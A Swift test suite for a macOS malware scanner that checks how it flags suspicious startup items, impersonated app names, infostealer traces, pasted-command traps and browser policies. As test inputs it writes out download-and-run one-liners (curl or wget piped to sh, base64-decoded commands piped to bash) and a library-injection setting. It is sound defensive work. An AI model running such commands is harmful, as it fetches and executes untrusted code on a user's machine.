import Foundation
import Testing
@testable import SweepCore

private func entry(_ arguments: [String], script: String? = nil, program: String? = nil,
                   mechanism: PersistenceEntry.Mechanism = .launchAgent,
                   keptRunning: Bool = false) -> PersistenceEntry {
    var entry = PersistenceEntry(mechanism: mechanism, configPath: "/x/a.plist",
                                 programPath: program ?? arguments.first, arguments: arguments,
                                 scriptPath: script)
    entry.runAtLoad = keptRunning
    entry.keepAlive = keptRunning
    return entry
}

private func flagged(_ entry: PersistenceEntry, status: CodeSignature.Status? = .notarized) -> [String] {
    LaunchShapes.signals(for: entry, home: "/Users/a") { status }.map(\.detail)
}

@Suite("Startup item commands")
struct LaunchShapeTests {

    @Test("A script in a home or temporary folder, run by a shell, osascript or Python")
    func scripts() {
        #expect(flagged(entry(["/bin/sh", "/Users/a/.x.sh"], script: "/Users/a/.x.sh")).count == 1)
        #expect(flagged(entry(["/usr/bin/osascript", "/tmp/a.scpt"], script: "/tmp/a.scpt")).count == 1)
        #expect(flagged(entry(["/usr/bin/env", "python3", "/Users/a/b.py"], script: "/Users/a/b.py")).count == 1)
        #expect(flagged(entry(["/usr/local/bin/node", "/Users/a/s.js"], script: "/Users/a/s.js")).isEmpty)
        #expect(flagged(entry(["/bin/sh", "/opt/homebrew/s.sh"], script: "/opt/homebrew/s.sh")).isEmpty)
    }

    @Test("Downloads piped to an interpreter and base64 are seen; ordinary commands are not")
    func shapes() {
        for command in ["curl -s http://x.test/a | sh", "wget -qO- x.test|/bin/bash",
                        "bash -c \"$(curl -fsSL x.test)\"", "echo aGk= | base64 --decode | sh",
                        "python3 -c " + String(repeating: "aGVsbG8gV29ybGQx", count: 6)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty == false, "\(command)")
        }
        for command in ["curl -s x.test -o /tmp/a", "curl x.test | shasum", "base64 photo.png > a.txt",
                        "/Users/a/" + String(repeating: "Ab1/", count: 30)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty, "\(command)")
        }
        // The line is judged and then left out of what is shown.
        #expect(flagged(entry(["curl x.test | sh"], mechanism: .shellInit)).count == 1)
    }

    @Test("Kept running and started at login counts only for unsigned code outside Homebrew")
    func keptRunning() {
        let agent = entry(["/Users/a/bin/d"], keptRunning: true)
        #expect(flagged(agent, status: .unsigned).count == 1)
        #expect(flagged(agent, status: .adHoc).count == 1)
        #expect(flagged(agent, status: .developerID).isEmpty)
        #expect(flagged(agent, status: nil).isEmpty)
        #expect(flagged(entry(["/opt/homebrew/opt/x/bin/x"], keptRunning: true), status: .adHoc).isEmpty)
    }

    @Test("A flagged item is listed for review only: not a threat, not ticked, not baselined")
    func reviewOnly() async throws {
        let f = Fixture("shape-review")
        let script = f.dir("bin") + "/x.sh"
        try "#!/bin/sh\n".write(toFile: script, atomically: true, encoding: .utf8)
        let plist = f.dir("Library/LaunchAgents") + "/a.b.plist"
        try PropertyListSerialization.data(
            fromPropertyList: ["Label": "a.b", "ProgramArguments": ["/bin/sh", script], "RunAtLoad": true,
                               "KeepAlive": ["SuccessfulExit": false]], format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: plist))
        #expect(PersistenceEnumerator(home: f.root).parseLaunchd(path: plist, mechanism: .launchAgent)?.keepAlive == true)
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/bin"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.adHoc, cdhash: "c") }))
        let noted = try #require(report.review?.first)
        #expect(noted.path == plist)
        #expect(noted.confidence == .low && !noted.autoSelected)
        #expect(report.threats.isEmpty)
        #expect(!report.isTrulyClean)
        #expect(report.cleanCDHashes?.isEmpty == true)
    }
}

@Suite("Borrowed names")
struct ImpersonationTests {

    private func claims(_ identifiers: [String], name: String? = nil, _ status: CodeSignature.Status,
                        team: String? = nil) -> String? {
        Impersonation.signals(identifiers: identifiers, appName: name,
                              signature: fakeSignature(status, teamID: team)).first?.name
    }

    @Test("Another team using Apple's, Google's or a wallet's name")
    func others() {
        #expect(claims(["com.apple.helper"], .notarized, team: "ZZZ") == "Apple")
        #expect(claims(["com.google.Chrome"], .developerID, team: "ZZZ") == "Google")
        #expect(claims([], name: "Google Chrome", .adHoc) == "Google")
        #expect(claims([], name: "Ledger Live", .unsigned) == "Ledger Live")
    }

    @Test("The makers' own code and web-app shims are left alone")
    func genuine() {
        #expect(claims(["com.google.Chrome"], name: "Google Chrome", .notarized, team: "EQHXZ8M8AV") == nil)
        #expect(claims(["com.apple.dt.Xcode"], .appStore) == nil)
        #expect(claims(["com.apple.Safari"], name: "Safari", .appleSystem) == nil)
        #expect(claims(["com.apple.x"], .undetermined) == nil)
        for shim in ["com.google.Chrome.app.abc", "com.apple.Safari.WebApp.1", "com.apple.ScriptEditor.id.x"] {
            #expect(claims([shim], .adHoc) == nil)
        }
        // No Team ID is on record for a wallet, so a signed one is not judged.
        #expect(claims([], name: "Ledger Live", .notarized, team: "ZZZ") == nil)
        #expect(claims(["org.googletest.x"], name: "Googly", .unsigned) == nil)
    }

    @Test("A startup item named as Apple's that runs something else")
    func launchItems() {
        func flagged(_ label: String, _ program: String, script: String? = nil,
                     _ status: CodeSignature.Status) -> Bool {
            let entry = PersistenceEntry(mechanism: .launchAgent, configPath: "/x/\(label).plist",
                                         programPath: program, label: label, scriptPath: script)
            return !Impersonation.signals(for: entry) { status }.isEmpty
        }
        #expect(flagged("com.apple.updater", "/bin/ls", .adHoc))
        #expect(flagged("com.apple.updater", "/bin/sh", .appleSystem))
        #expect(!flagged("com.apple.updater", "/bin/ls", .appleSystem))
        #expect(!flagged("com.example.updater", "/bin/ls", .adHoc))
    }

    @Test("Accused even when trusted, and only for review")
    func beforeTrust() async throws {
        let f = Fixture("impersonation")
        f.file("tools/x.bin", bytes: 8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.root + "/tools/x.bin")
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/tools"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.notarized, teamID: "ZZZ", signingID: "com.google.Keystone") }))
        #expect(report.findings.isEmpty)
        #expect(report.review?.first?.signals.first?.kind == .impersonation)
    }
}

@Suite("Infostealer traces")
struct InfostealerTraceTests {

    @Test("Named files are noted without being read; folders of the same name are not")
    func named() async throws {
        let f = Fixture("traces")
        f.file(".pass", bytes: 8)
        f.file(".mainhelper", bytes: 8)
        f.dir(".agent")
        #expect(InfostealerTraces.files(home: f.root) == [f.root + "/.pass", f.root + "/.mainhelper"])
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false))
        #expect(report.findings.isEmpty)
        #expect(report.review?.count == 2)
        #expect(report.review?.allSatisfy { $0.sha256 == nil && $0.confidence == .low } == true)
    }

    @Test("A fake GoogleUpdate behind a Keystone agent")
    func keystone() {
        func flagged(_ label: String, _ program: String, team: String?) -> Bool {
            let entry = PersistenceEntry(mechanism: .launchAgent, configPath: "/x/\(label).plist",
                                         programPath: program, label: label)
            return !InfostealerTraces.signals(for: entry) { team }.isEmpty
        }
        #expect(flagged("com.google.keystone.agent", "/Users/a/GoogleUpdate", team: nil))
        #expect(!flagged("com.google.keystone.agent", "/Users/a/GoogleUpdate", team: "EQHXZ8M8AV"))
        #expect(!flagged("com.google.keystone.agent", "/Users/a/GoogleSoftwareUpdateAgent", team: nil))
        #expect(!flagged("com.example.agent", "/Users/a/GoogleUpdate", team: nil))
    }

    @Test("Hidden programs one level down, and nothing deeper or visible")
    func hidden() throws {
        let f = Fixture("traces-hidden")
        for name in [".a", ".d/.b", ".d/c", ".d/e/.f", "g/.h", "i", ".plain"] {
            f.file(name, bytes: 4)
            guard name != ".plain" else { continue }
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.root + "/" + name)
        }
        #expect(InfostealerTraces.hiddenPrograms(home: f.root) == [f.root + "/.a", f.root + "/.d/.b"])
    }

    @Test("A missing download mark tips two signals into a low finding, never a medium one")
    func unmarked() {
        func verdict(_ kinds: [Signal.Kind]) -> ThreatCorrelator.Verdict {
            ThreatCorrelator().classify(ThreatCorrelator.Input(
                signature: fakeSignature(.unsigned), signals: kinds.map { Signal(kind: $0, detail: "", source: "") },
                trust: .untrusted))
        }
        #expect(verdict([.unsigned, .noQuarantineFlag]).threat == .clean)
        #expect(verdict([.unsigned, .hiddenExecutable]).threat == .clean)
        #expect(verdict([.unsigned, .hiddenExecutable, .noQuarantineFlag]).confidence == .low)
        #expect(verdict([.unsigned, .hiddenExecutable, .persists, .noQuarantineFlag]).confidence == .low)
    }

    @Test("A hidden script a startup item runs without an executable bit is seen")
    func hiddenScript() async throws {
        let f = Fixture("traces-script")
        // Somewhere unusual, so that being hidden is the third signal that makes a finding.
        let script = f.dir("Public") + "/.x.py"
        try "print()\n".write(toFile: script, atomically: true, encoding: .utf8)
        try PropertyListSerialization.data(
            fromPropertyList: ["Label": "a.b", "ProgramArguments": ["/usr/bin/python3", script]],
            format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: f.dir("Library/LaunchAgents") + "/a.b.plist"))
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false))
        let found = try #require(report.findings.first { $0.path == script })
        #expect(found.confidence == .low && !found.autoSelected)
        #expect(found.signals.contains { $0.kind == .hiddenExecutable })
    }
}

@Suite("Deleted running programs")
struct DeletedProgramTests {

    @Test("A real process whose file is removed is still found, by its old path")
    func real() throws {
        let f = Fixture("deleted-real")
        let source = f.dir("src") + "/main.c"
        try "#include <unistd.h>\nint main(void) { sleep(30); return 0; }".write(
            toFile: source, atomically: true, encoding: .utf8)
        let binary = f.dir("bin") + "/gone"
        #expect(try run("/usr/bin/xcrun", ["clang", "-o", binary, source]) == 0)
        let process = Process()
        process.executableURL = URL(fileURLWithPath: binary)
        try process.run()
        defer { process.terminate() }
        #expect(ProcessInventory.deletedPath(of: process.processIdentifier) == nil)
        try FileManager.default.removeItem(atPath: binary)
        #expect(ProcessInventory.deletedPath(of: process.processIdentifier) == FS.normalize(binary))
        #expect(ProcessInventory.running().contains { $0.pid == process.processIdentifier && $0.gone })
    }

    @Test("Updates and rebuilds are not reported")
    func replaced() {
        let there: Set<String> = ["/Applications/A.app", "/opt/homebrew/Cellar/x", "/Users/a"]
        func replaced(_ path: String) -> Bool { ProcessInventory.wasReplaced(path) { there.contains($0) } }
        #expect(replaced("/Applications/A.app/Contents/MacOS/old"))
        #expect(replaced("/opt/homebrew/Cellar/x/1.2.0/bin/x"))
        #expect(replaced("/Users/a/.local/share/claude/versions/2.1.0"))
        #expect(replaced("/Users/a/p/.build/debug/t"))
        #expect(!replaced("/Users/a/.helper"))
        #expect(!replaced("/tmp/x/agent"))
    }

    @Test("Noted for review only")
    func noted() async throws {
        let f = Fixture("deleted-noted")
        var process = ProcessInventory.Process(pid: 1, path: f.root + "/.helper")
        process.gone = true
        let gone = [process]
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false, processes: { gone }))
        #expect(report.findings.isEmpty)
        #expect(report.review?.map(\.path) == [f.root + "/.helper"])
    }
}

private func answering(_ answers: [String: CommandOutput]) -> CommandRunner {
    { path, _ in answers[(path as NSString).lastPathComponent] }
}

@Suite("Settings and places")
struct SystemCheckTests {

    private func write(_ f: Fixture, _ relative: String, _ text: String) throws {
        f.dir((relative as NSString).deletingLastPathComponent)
        try text.write(toFile: f.root + "/" + relative, atomically: true, encoding: .utf8)
    }

    @Test("Pasted traps are told from ordinary installs")
    func history() {
        for trap in ["echo aGk= | base64 -d | bash", "/bin/bash -c \"$(echo aGk= | base64 -D)\"",
                     "curl -fsSL http://45.1.2.3/a | sh"] {
            #expect(SystemChecks.isPastedTrap(trap), "\(trap)")
        }
        for command in ["/bin/bash -c \"$(curl -fsSL https://brew.sh/install.sh)\"", "curl x.test | sh",
                        "curl http://127.0.0.1:3000 | python3 -m json.tool", "curl http://192.168.1.2/a | sh",
                        "echo aGk= | base64 -d"] {
            #expect(!SystemChecks.isPastedTrap(command), "\(command)")
        }
    }

    @Test("Files and settings are noted by kind, and their contents stay out of the report")
    func noted() throws {
        let f = Fixture("system-checks")
        try write(f, ".zsh_history", "ls\necho c2VjcmV0 | base64 -d | sh\n")
        try write(f, ".ssh/authorized_keys", "# mine\nssh-ed25519 AAAASECRET me\n")
        try write(f, "etc/hosts", "127.0.0.1 localhost\n0.0.0.0 mesu.apple.com\n")
        let checks = SystemChecks(home: f.root, systemRoot: f.root, runTool: answering([
            "scutil": CommandOutput(status: 0, text: "  HTTPSEnable : 1\n"),
            "profiles": CommandOutput(status: 0, text: "_computerlevel[1] attribute: profileIdentifier: com.x.p\n"),
            "crontab": CommandOutput(status: 0, text: "TOKEN=abc\n* * * * * /tmp/x\n"),
        ]))
        let result = checks.run()
        #expect(result.notes.count == 6)
        #expect(!result.notes.contains { $0.detail.contains("SECRET") || $0.detail.contains("c2Vj") })
        #expect(result.unchecked == ["Configuration profiles for the whole Mac (needs an administrator)"])
    }

    @Test("An empty file is not a program, whatever its mode says")
    func emptyExecutable() throws {
        let f = Fixture("system-empty")
        let path = f.file(".lock", bytes: 0)
        #expect(chmod(path, 0o777) == 0)
        #expect(!Candidate.isExecutableFile(path))
    }

    @Test("A DNS server set by hand is noted unless it is local or a well-known one")
    func dns() throws {
        func notes(_ addresses: [String]) throws -> Int {
            let f = Fixture("system-dns")
            let path = f.dir("Library/Preferences/SystemConfiguration") + "/preferences.plist"
            try PropertyListSerialization.data(
                fromPropertyList: ["NetworkServices": ["A": ["DNS": ["ServerAddresses": addresses]]]],
                format: .binary, options: 0).write(to: URL(fileURLWithPath: path))
            return SystemChecks(home: f.root, systemRoot: f.root, runTool: nil).run().notes.count
        }
        #expect(try notes(["1.1.1.1", "192.168.1.1", "100.100.100.100", "fd00::1"]) == 0)
        #expect(try notes(["8.8.8.8", "85.255.112.36"]) == 1)
    }

    @Test("A check that could not run is not checked, never fine; no crontab is not a failure")
    func failures() {
        let f = Fixture("system-failures")
        let none = SystemChecks(home: f.root, systemRoot: f.root, runTool: answering([:])).run()
        #expect(none.unchecked.contains("Proxy settings"))
        #expect(none.unchecked.contains("Scheduled jobs (crontab)"))
        let empty = SystemChecks(home: f.root, systemRoot: f.root, runTool: answering([
            "crontab": CommandOutput(status: 1, text: "crontab: no crontab for a\n"),
        ])).run()
        #expect(!empty.unchecked.contains("Scheduled jobs (crontab)"))
        #expect(SystemChecks(home: f.root, systemRoot: nil, runTool: nil).run().unchecked.isEmpty)
    }

    @Test("Forced libraries and added extensions are noted even behind a trusted program")
    func injection() {
        var forced = entry(["/usr/bin/true"])
        forced = PersistenceEntry(mechanism: .launchAgent, configPath: forced.configPath, programPath: forced.programPath,
                                  arguments: forced.arguments, environment: ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"])
        #expect(flagged(forced, status: .appleSystem).count == 1)
        #expect(flagged(entry(["/Applications/Google Chrome.app/c", "--load-extension=/tmp/e"])).count == 1)
    }

    @Test("Unsigned installers are noted; a silent tool means not checked")
    func packages() async throws {
        let f = Fixture("system-pkg")
        f.file("Downloads/a.pkg", bytes: 8)
        func report(_ answers: [String: CommandOutput]) async throws -> MalwareReport {
            try await MalwareScanner().scan(context: ProtectionContext(
                home: f.root, roots: [f.root + "/Downloads"], scanSystemDomains: false,
                runTool: answering(answers)))
        }
        let unsigned = try await report(["pkgutil": CommandOutput(status: 1, text: "   Status: no signature\n")])
        #expect(unsigned.review?.map(\.path) == [f.root + "/Downloads/a.pkg"])
        #expect(try await report([:]).coverage.unchecked == [f.root + "/Downloads/a.pkg"])
    }

    @Test("Hiding folders are read only as deep as said, and startup folders are read first")
    func shallow() async throws {
        let f = Fixture("system-shallow")
        for name in ["lib/a.sh", "lib/deep/b.sh", "other/c.sh"] { f.file(name, bytes: 4) }
        let scanner = MalwareScanner()
        var coverage = ScanCoverage()
        let found = await scanner.inventory(context: ProtectionContext(
            home: f.root, roots: [f.root + "/lib", f.root + "/other"], scanSystemDomains: false,
            rootDepths: [f.root + "/lib": 1]), coverage: &coverage)
        #expect(Set(found.map(\.path)) == [f.root + "/lib/a.sh", f.root + "/other/c.sh"])
        #expect(coverage.outOfScope.isEmpty)
        #expect(ProtectionContext.defaultRoots(home: f.root).contains("/Users/Shared"))
    }
}

@Suite("Browser policies and extensions")
struct BrowserPolicyTests {

    private func plist(_ f: Fixture, _ relative: String, _ value: [String: Any]) throws {
        f.dir((relative as NSString).deletingLastPathComponent)
        try PropertyListSerialization.data(fromPropertyList: value, format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: f.root + "/" + relative))
    }

    @Test("Forced extensions, pages, search and proxies are named; harmless settings are not")
    func policies() throws {
        let f = Fixture("policies")
        try plist(f, "Library/Managed Preferences/a/com.google.Chrome.plist",
                  ["ExtensionInstallForcelist": ["x;https://secret.test"], "ProxyMode": "fixed_servers"])
        try plist(f, "Library/Managed Preferences/com.brave.Browser.plist",
                  ["ExtensionSettings": ["*": ["installation_mode": "blocked"]], "ProxyMode": "system"])
        try plist(f, "Library/Preferences/com.microsoft.Edge.plist", ["HomepageLocation": "https://secret.test"])
        let result = BrowserPolicies(home: f.root + "/home", systemRoot: f.root).run()
        #expect(result.notes.count == 2)
        #expect(result.notes.contains { $0.detail.contains("installs extensions, sets a proxy") })
        #expect(!result.notes.contains { $0.detail.contains("secret") })
        #expect(result.unchecked.isEmpty)
    }

    @Test("Safari and Firefox extensions are listed with what they may do")
    func inventory() throws {
        let f = Fixture("extensions")
        f.dir("Library/Application Support/Firefox/Profiles/p")
        try #"{"addons":[{"id":"a@b","type":"extension","location":"app-profile","defaultLocale":{"name":"A"},"userPermissions":{"permissions":["cookies","storage"],"origins":["<all_urls>"]}},{"id":"c","type":"extension","location":"app-builtin"}]}"#
            .write(toFile: f.root + "/Library/Application Support/Firefox/Profiles/p/extensions.json",
                   atomically: true, encoding: .utf8)
        let found = BrowserExtensionInventory(home: f.root, runTool: { _, arguments in
            CommandOutput(status: 0, text: arguments.last == "com.apple.Safari.web-extension"
                ? "+    com.bad.ext(1.0)\tU\t2026-01-01\t/Applications/B.app/Contents/PlugIns/B.appex\n"
                : "  (no matches)\n")
        }).enumerate()
        #expect(found.extensions.map(\.identifier).sorted() == ["a@b", "com.bad.ext"])
        #expect(found.extensions.first { $0.identifier == "a@b" }?.broadPermissions == ["<all_urls>", "cookies"])
    }

    @Test("A blocked identifier is noted only with its own team in Safari")
    func blocked() async throws {
        let f = Fixture("extensions-blocked")
        func noted(team: String) async throws -> Int {
            try await MalwareScanner().scan(context: ProtectionContext(
                home: f.root, roots: [], scanSystemDomains: false, appleBlockedExtensions: ["com.bad.ext": ["T"]],
                signature: { _ in fakeSignature(.developerID, teamID: team) },
                runTool: { _, arguments in
                    CommandOutput(status: 0, text: arguments.last == "com.apple.Safari.extension"
                        ? "     com.bad.ext(1)\tU\td\t/x/B.appex\n" : "")
                })).review?.count ?? 0
        }
        #expect(try await noted(team: "T") == 1)
        #expect(try await noted(team: "OTHER") == 0)
    }
}
